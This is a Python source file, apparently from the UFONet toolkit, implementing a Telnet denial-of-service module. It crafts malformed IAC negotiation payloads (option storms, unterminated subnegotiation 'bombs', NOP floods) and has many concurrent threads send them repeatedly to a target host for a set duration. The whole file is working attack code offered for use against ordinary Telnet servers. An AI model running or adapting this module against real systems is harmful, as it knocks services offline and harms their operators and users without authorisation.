#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import random, socket, threading
from core.mods._attack_common import (
    MAX_CONCURRENCY, MAX_DURATION, AttackError, AttackStats, SocketRegistry,
    bounded_float, bounded_int, close_socket, effective_concurrency, format_rate,
    parse_host_port, resolve_addresses, run_bounded_workers,
)

IAC = 255
WILL = 251
WONT = 252
DO = 253
DONT = 254
SB = 250
SE = 240
NOP = 241

ECHO = 1
SGA = 3
STATUS = 5
TIMING_MARK = 6
TERMINAL_TYPE = 24
NAWS = 31
TERMINAL_SPEED = 32
LINEMODE = 34
X_DISPLAY = 35
ENVIRON = 36
AUTHENTICATION = 37
ENCRYPT = 38
NEW_ENVIRON = 39
BINARY = 0

NEGOTIABLE_OPTIONS = (ECHO, SGA, STATUS, TIMING_MARK, TERMINAL_TYPE, NAWS, TERMINAL_SPEED, LINEMODE, X_DISPLAY, ENVIRON, AUTHENTICATION, ENCRYPT, NEW_ENVIRON, BINARY)

MODES = ("storm", "sb", "nop", "combined")

def build_will_do_storm():
    buffer = bytearray()
    for option in NEGOTIABLE_OPTIONS:
        buffer += bytes([IAC, WILL, option])
        buffer += bytes([IAC, DO, option])
        buffer += bytes([IAC, WONT, option])
        buffer += bytes([IAC, DONT, option])
        buffer += bytes([IAC, WILL, option])
        buffer += bytes([IAC, DO, option])
    return bytes(buffer)

def build_sb_bomb():
    buffer = bytearray()
    buffer += bytes([IAC, SB, TERMINAL_TYPE, 0])
    buffer += bytes([IAC, IAC])
    buffer += bytes([IAC, SB, NEW_ENVIRON, 0])
    buffer += bytes([IAC, SB, NAWS])
    for option in (TERMINAL_TYPE, ENVIRON, NAWS):
        buffer += bytes([IAC, SB, option, 1])
        buffer += bytes([IAC])
    return bytes(buffer)

def build_nop_interleave():
    buffer = bytearray()
    for _ in range(64):
        buffer += bytes([IAC, NOP])
    for option in NEGOTIABLE_OPTIONS:
        buffer += bytes([IAC, NOP, IAC, WILL, option, IAC, NOP, IAC, DO, option])
    return bytes(buffer)

def build_combined_payload():
    buffer = bytearray()
    for option in NEGOTIABLE_OPTIONS:
        buffer += bytes([IAC, WILL, option, IAC, WONT, option, IAC, DO, option, IAC, DONT, option])
    buffer += build_sb_bomb()
    buffer += build_nop_interleave()
    return bytes(buffer)

def build_payload(mode):
    selected = str(mode or "combined").strip().lower()
    if selected not in MODES:
        raise AttackError("mode must be one of %s" % ", ".join(MODES))
    if selected == "storm":
        return build_will_do_storm()
    if selected == "sb":
        return build_sb_bomb()
    if selected == "nop":
        return build_nop_interleave()
    return build_combined_payload()

class TELNETIAC(object):
    def __init__(self, concurrency=32, timeout=10.0, mode="combined", port=23, allow_private=False, config=None):
        self.config = config
        self.concurrency = effective_concurrency(bounded_int(concurrency, "concurrency", 1, MAX_CONCURRENCY))
        self.timeout = bounded_float(timeout, "timeout", 0.1, 60.0)
        if config is not None and config.timeout:
            self.timeout = bounded_float(config.timeout, "timeout", 0.1, 60.0)
        self.mode = str(mode or "combined").strip().lower()
        if self.mode not in MODES:
            raise AttackError("mode must be one of %s" % ", ".join(MODES))
        self.port = bounded_int(port, "port", 1, 65535)
        self.allow_private = bool(allow_private)

    def _worker(self, worker_id, stop_event, stats, address, payload, socket_registry):
        family, host = address
        sock = None
        try:
            while not stop_event.is_set():
                try:
                    if sock is None:
                        sock = socket.socket(family, socket.SOCK_STREAM)
                        sock.settimeout(self.timeout)
                        sock.connect((host, self.port))
                        socket_registry.register(sock)
                    sock.sendall(payload)
                    if self.config is not None:
                        self.config.pace()
                    stats.increment("bytes", len(payload))
                    stats.increment("writes")
                except Exception:
                    stats.increment("errors")
                    if sock is not None:
                        socket_registry.unregister(sock)
                        close_socket(sock)
                        sock = None
                    stop_event.wait(0.05)
        finally:
            if sock is not None:
                socket_registry.unregister(sock)
                close_socket(sock)

    def attacking(self, target, duration):
        run_seconds = bounded_int(duration, "duration", 1, MAX_DURATION)
        host, target_port = parse_host_port(target, self.port)
        port = target_port
        addresses = resolve_addresses(host, port, allow_private=self.allow_private)
        payload = build_payload(self.mode)
        print("[Info] [AI] [TELNETIAC] Ready: %s:%d (%ds, %d workers, mode=%s)" % (host, port, run_seconds, self.concurrency, self.mode))
        socket_registry = SocketRegistry()
        chosen = random.choice(addresses)
        def worker(worker_id, stop_event, stats):
            self._worker(worker_id, stop_event, stats, chosen, payload, socket_registry)
        stats, elapsed = run_bounded_workers(worker, self.concurrency, run_seconds, name="UFONet-TELNETIAC", socket_registry=socket_registry)
        snapshot = stats.snapshot()
        writes = snapshot.get("writes", 0)
        errors = snapshot.get("errors", 0)
        print("[Info] [AI] [TELNETIAC] Complete: writes=%d bytes=%d errors=%d rate=%.0f writes/s" % (writes, snapshot.get("bytes", 0), errors, format_rate(writes, elapsed)))
        return True
